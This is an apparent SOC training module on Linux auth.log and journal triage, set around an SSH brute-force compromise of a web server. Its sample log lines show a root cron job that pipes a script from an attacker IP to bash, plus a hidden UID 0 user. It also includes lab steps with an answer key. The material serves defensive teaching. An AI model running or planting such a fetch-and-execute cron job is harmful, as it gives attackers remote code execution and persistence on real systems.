---
id: m3-linux-auth-and-syslog
lang: en
title: "Linux auth logs and syslog"
minutes: 150
outcomes:
  - "Read sshd, sudo, PAM and cron entries in auth.log and the systemd journal."
  - "Detect SSH brute force, the moment of compromise, and privilege escalation."
  - "Find persistence left behind on a Linux host: users, keys, cron, services."
  - "Correlate Linux evidence across servers in UTC, accounting for clock skew."
kit: "lil-soc@0.1.0"
signoff: {expert: pending, date: pending}
book: complete
---
## Ticket

**From:** Wanjiru Kamau
**Subject:** The Nairobi web server's SSH port

Somebody opened SSH on the Nairobi customer-portal server to the internet "for a quick fix" and forgot to close it. That was nine days ago. Tell me whether anyone got in — and if so, what they did, in order, with the exact log lines as proof.

## Before you begin

The lab gives you nine days of logs from the server, including rotated and compressed files and a journal export. You need only the tools every Linux box already has: `grep`, `zgrep`, `awk`, `sort`, and `journalctl` concepts.

```console
$ ls SOC/S1/m3/nbo-portal/
auth.log  auth.log.1  auth.log.2.gz  auth.log.3.gz  syslog  syslog.1  journal.json
$ zgrep -hc "Failed password" SOC/S1/m3/nbo-portal/auth.log*
4137
```

The one idea to hold: **an SSH brute force is loud, but the one line that matters is quiet** — thousands of `Failed password` lines, and then a single `Accepted password` from the same IP. That transition is the moment of compromise, and everything you need to answer the ticket follows from finding it and reading forward: the sudo to a shell, the new UID 0 user, the cron job, the key added to root. You will also learn to read *across* rotated files and the journal, because attackers and log rotation both create gaps, and a gap you do not account for is a story you get wrong.

## Concept

On Ubuntu and Debian, authentication events go to **`/var/log/auth.log`** (Red Hat family: `/var/log/secure`). The **systemd journal** holds the same and more — `journalctl -u ssh`, `journalctl _COMM=sudo`, `journalctl --since "2027-05-03"`. General system messages go to **`/var/log/syslog`**. Logs **rotate**: today's is `auth.log`, yesterday's `auth.log.1`, older ones `auth.log.2.gz` and so on — so you search them all with `zgrep -h … auth.log*`.

### Lines to recognise

```text
sshd[2210]: Failed password for invalid user admin from 203.0.113.5 port 52114 ssh2
sshd[2210]: Failed password for root from 203.0.113.5 port 52114 ssh2
sshd[2301]: Accepted password for deploy from 203.0.113.77 port 40212 ssh2
sshd[2301]: Accepted publickey for wanjiru from 192.0.2.10 port 50111 ssh2: ED25519 SHA256:...
sshd[2301]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)
sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
useradd[2450]: new user: name=sysupd, UID=0, GID=0, home=/root, shell=/bin/bash
CRON[2601]: (root) CMD (curl -s http://203.0.113.77/u.sh | bash)
```

### What to look for

| Signal | Lines | Why |
|---|---|---|
| Brute force | many `Failed password` / `invalid user` from one IP | guessing credentials |
| Spraying | failures across many usernames, few each | staying under lockout |
| Compromise | `Accepted password` after many failures, same IP | the break-in moment |
| Wrong auth type | `Accepted password` where only keys are allowed | policy violated / stolen password |
| Privilege escalation | `sudo … COMMAND=/usr/bin/bash`, edits to `/etc/sudoers` | becoming root |
| Second root | `useradd … UID=0` | a hidden administrator |
| Persistence | new cron, new `authorized_keys`, new systemd service | surviving reboot |
| Anti-forensics | truncated or missing logs, cleared journal | covering tracks |

### The journal says the same, queryably

Where the host uses systemd, the journal answers the same questions with fields instead of text-scraping — useful when a log file was rotated away or truncated:

```bash
# every sudo-to-root and every successful ssh logon, newest first, since the incident day
journalctl _COMM=sshd --since "2027-05-16" | grep -E "Accepted|Failed"
journalctl _COMM=sudo --since "2027-05-16" | grep "COMMAND="
journalctl _COMM=useradd --since "2027-05-16"
```

The journal is harder for an attacker to tamper with piecemeal than a flat file, so when `auth.log` and the journal disagree, the journal is usually the one to trust.

### Correlate carefully

Work in **UTC**, line the attacker's IP up across the SSH, web and firewall logs, and write down any **clock skew** (a server a few minutes fast or slow) so your timeline across machines is honest.

**Interactive:** Nine days on the internet. A server with an open SSH port, the noise of daily scanning — and on day six the noise turns into a break-in, shown by one line.

## Watch it done

Wanjiru triages on the host, because the SIEM was missing this server's data (as it often is during an incident):

```bash
# who is hammering us, and how much?
zgrep -h "Failed password" SOC/S1/m3/nbo-portal/auth.log* \
  | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn | head
# did anyone get in?
zgrep -h "Accepted" SOC/S1/m3/nbo-portal/auth.log*
# everything the winning IP did
zgrep -h "203.0.113.77" SOC/S1/m3/nbo-portal/auth.log* | head -50
# the usual persistence spots
zgrep -hE "useradd|usermod|sudo:|CRON|authorized_keys" SOC/S1/m3/nbo-portal/auth.log* SOC/S1/m3/nbo-portal/syslog*
```

The fourth command prints the whole intrusion as a handful of lines, in order — the single quiet `Accepted` in the middle of the noise, then root:

```text
02:14:51 sshd[2301]: Accepted password for deploy from 203.0.113.77 port 40212 ssh2
02:15:10 sudo:   deploy : ... USER=root ; COMMAND=/usr/bin/bash
02:16:00 useradd[2450]: new user: name=sysupd, UID=0, GID=0, home=/root, shell=/bin/bash
02:17:20 CRON[2601]: (root) CMD (curl -s http://203.0.113.77/u.sh | bash)
```

The `deploy` account — a weak password set by a contractor — accepted a **password** login from `203.0.113.77` on day 6, after 4,100 failures. Within four minutes: `sudo` to a bash shell, a new **UID 0** user `sysupd`, a **root cron job** piping a script from the attacker's server to bash, and a new **`authorized_keys`** entry for root. "Compromise confirmed," she writes, "full root, three persistence mechanisms — rebuild the box, do not just clean it."

## Lab

The kit provides `SOC/S1/m3/nbo-portal/` with nine days of `auth.log` (rotated and compressed), `syslog`, and a journal export in JSON.

1. **Rank brute-force sources** with dates, counts and usernames tried:

```bash
zgrep -h "Failed password" SOC/S1/m3/nbo-portal/auth.log* \
  | awk '{for(i=1;i<=NF;i++) if($i=="from") ip=$(i+1)} {print ip}' \
  | sort | uniq -c | sort -rn | head
```

2. **Find the compromise**: the time, account, source IP and method (password or key) of the first `Accepted` from a brute-forcing IP. One line isolates it, across the rotated files:

```bash
zgrep -h "Accepted" SOC/S1/m3/nbo-portal/auth.log* | sort | head -1
# Accepted password (not publickey) from a known brute-force IP = the break-in
```
3. **List every attacker action afterwards**, each with its time and evidence line.
4. **Find the persistence mechanisms** — at least three (new user, cron, key, or service).
5. **Write `SOC/S1/m3/findings.md`** plus a five-step containment and recovery list (isolate, preserve evidence, identify persistence, rebuild vs clean, rotate credentials).
6. Run `lil-check soc-s1-m3`.

**Try it yourself:** before step 2, grep only `auth.log` (today's file, not `auth.log*`). If the compromise was on day 6 and today is day 9, do you find it? Explain in one line why searching `auth.log*` (all rotated files) is not optional.

## Common mistakes

- Searching only `auth.log` and missing everything in the rotated `.1`/`.gz` files — most of the history.
- Calling it a brute force and stopping. The `Accepted` line is the finding; the failures are only the lead-up.
- Ignoring the auth *method*: a `password` success where only keys are allowed means the policy was bypassed or a password was stolen.
- Cleaning the box (deleting the user, the cron) instead of rebuilding — with root persistence you can never be sure you found everything.
- Correlating local times across servers without noting clock skew, producing a timeline that is subtly wrong.

## Go deeper

`sshd` failure lines distinguish `invalid user` (the account does not exist — username guessing) from `Failed password for <real user>` (the account exists — password guessing), which is the Linux echo of the Windows SubStatus distinction from Mission 1. A jump from `invalid user` noise to `Failed password for deploy` means the attacker learned a real username — often from a web page, a leaked list, or an earlier recon step.

Two quieter persistence spots reward a look: a new key appended to `~/.ssh/authorized_keys` (which leaves little in auth.log beyond the later key-based `Accepted`), and a new or modified **systemd service** or **timer** (`systemctl`, files under `/etc/systemd/system/`) that re-launches a payload on boot. On a real host you would also check file modification times (`find / -newermt`), but the log is where the timeline starts.

**Think it through:** you find the `Accepted password` for `deploy`, but the four minutes after it are *missing* from auth.log — the file jumps from 02:14 to 02:31. What are the two explanations, and what do you check next? *(Either normal rotation fell in that window — check `auth.log.1`/`.gz` and the journal — or the attacker truncated the log; the journal export, which is harder to tamper with piecemeal, is the place to confirm which.)*

## Check yourself

1. Why search `auth.log*` rather than `auth.log`?
2. What single line marks the moment of compromise in an SSH brute force?
3. A server allows only key logins. You see `Accepted password for deploy`. Why is that alarming on its own?
4. Name three persistence mechanisms an attacker might leave on a Linux host.
5. One server's clock is seven minutes fast. How do you keep your cross-server timeline honest?

**Answers.**
1. Logs rotate, so most of the history lives in `auth.log.1` and the compressed `.gz` files; `auth.log` alone is only the most recent slice and usually misses the event.
2. The first `Accepted` (password or publickey) from an IP that had been producing many `Failed password` lines — the transition from failure to success.
3. It means the key-only policy was not actually enforced, or a valid password was stolen and used — either way the access control you relied on did not hold.
4. A new UID 0 user; a root cron job (or user crontab); a new entry in `authorized_keys`; a new systemd service or timer — any three.
5. Convert every timestamp to UTC and record the +7-minute offset explicitly, adjusting that server's events before lining them up against the firewall and web logs.

## Your variation

The server's clock was seven minutes fast. Show, with two example timestamps, how that changes your timeline when you correlate SSH `Accepted` with the firewall's record of the same connection, and state exactly how you would record the correction in `findings.md`.

## Workplace note

Exposed SSH with password logins is one of the most common ways Linux servers are compromised anywhere in the world. Most SOCs forward auth logs to a SIEM — but on-host triage with `grep`, `zgrep` and `journalctl` remains essential, because during a real incident the SIEM is very often missing exactly the host you need. The analyst who can work straight off the box is the one who gets the answer.
